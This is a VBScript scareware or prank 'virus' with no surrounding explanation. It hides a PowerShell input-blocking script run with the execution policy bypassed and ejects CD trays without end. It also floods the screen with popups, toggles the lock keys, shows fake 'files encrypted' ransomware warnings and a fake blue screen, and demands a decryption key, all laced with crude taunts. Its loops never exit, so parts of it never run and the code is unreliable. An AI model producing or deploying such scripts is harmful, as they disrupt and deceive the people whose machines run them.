Set Sapi = WScript.CreateObject("SAPI.SpVoice")
Set wshShell = WScript.CreateObject("WScript.Shell")
wshShell.Run "powershell.exe -ExecutionPolicy Bypass -File ""C:\path\to\blockinput.ps1""", 0, True
Set oWMP = CreateObject("WMPlayer.OCX.7")
Set colCDROMs = oWMP.cdromCollection

' Speak initial message
Sapi.Speak "Ten Gay Ten Gay My arse"

' Flashing CD/DVD tray
Do While colCDROMs.Count >= 1
    For i = 0 To colCDROMs.Count - 1
        'colCDROMs.Item(i).Eject
    Next
    WScript.Sleep 2000
    For i = 0 To colCDROMs.Count - 1
        colCDROMs.Item(i).Eject
    Next
   WScript.Sleep 2000
Loop

' Rapid chaotic popups with garbled text
Do
    MsgBox "█▓░ ⊠ ⊞ ⊟ ⎈ ⎊ ⎋ ⎌ ⎍ ⎎ ⎏", 16, "TENGE TENGE VIRUS"
    MsgBox "F!L3$ L0CK3D | AES-256 █▓░", 48, "3NCRY|2I0N C0M|2L3T3"
    WScript.Sleep 500
    wshShell.SendKeys "{CAPSLOCK}"
    wshShell.SendKeys "{NUMLOCK}"
    wshShell.SendKeys "{SCROLLLOCK}"
Loop

' Fake BSOD (simulated via fullscreen message)
Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objFile = objFSO.CreateTextFile("C:\BSOD.txt", True)
objFile.Write "A problem has been detected and Windows has been shut down to prevent damage to your computer." & vbCrLf
objFile.Write "If this is the first time you've seen this stop error screen, restart your computer." & vbCrLf
objFile.Write "If this appears again, disable or remove any newly installed hardware or software."
objFile.Close

wshShell.Run "notepad.exe C:\BSOD.txt", 3 ' Maximized
MsgBox "Your PC is now locked. Enter password to decrypt.", 16, "SYSTEM FATAL ERROR"

' Password loop with voice feedback
key = "TNG-2026-LOCKED-A1B2C3D4E5"
Do
    userInput = InputBox("ENTER DECRYPTION KEY:" & vbCrLf & "████████████████████", "ACCESS DENIED - TRIAL " & Int(Rnd*1000))
    If StrComp(userInput, key, vbTextCompare) = 0 Then
        Sapi.Speak "DECRYPTED!"
        MsgBox "DECRYPTION SUCCESSFUL!", 64, "FREE"
        Exit Do
    Else
        Sapi.Speak "ACCESS DENIED!"
        MsgBox "ERROR: INVALID KEY - SYSTEM LOCKED", 16, "SECURITY BREACH"
    End If
Loop

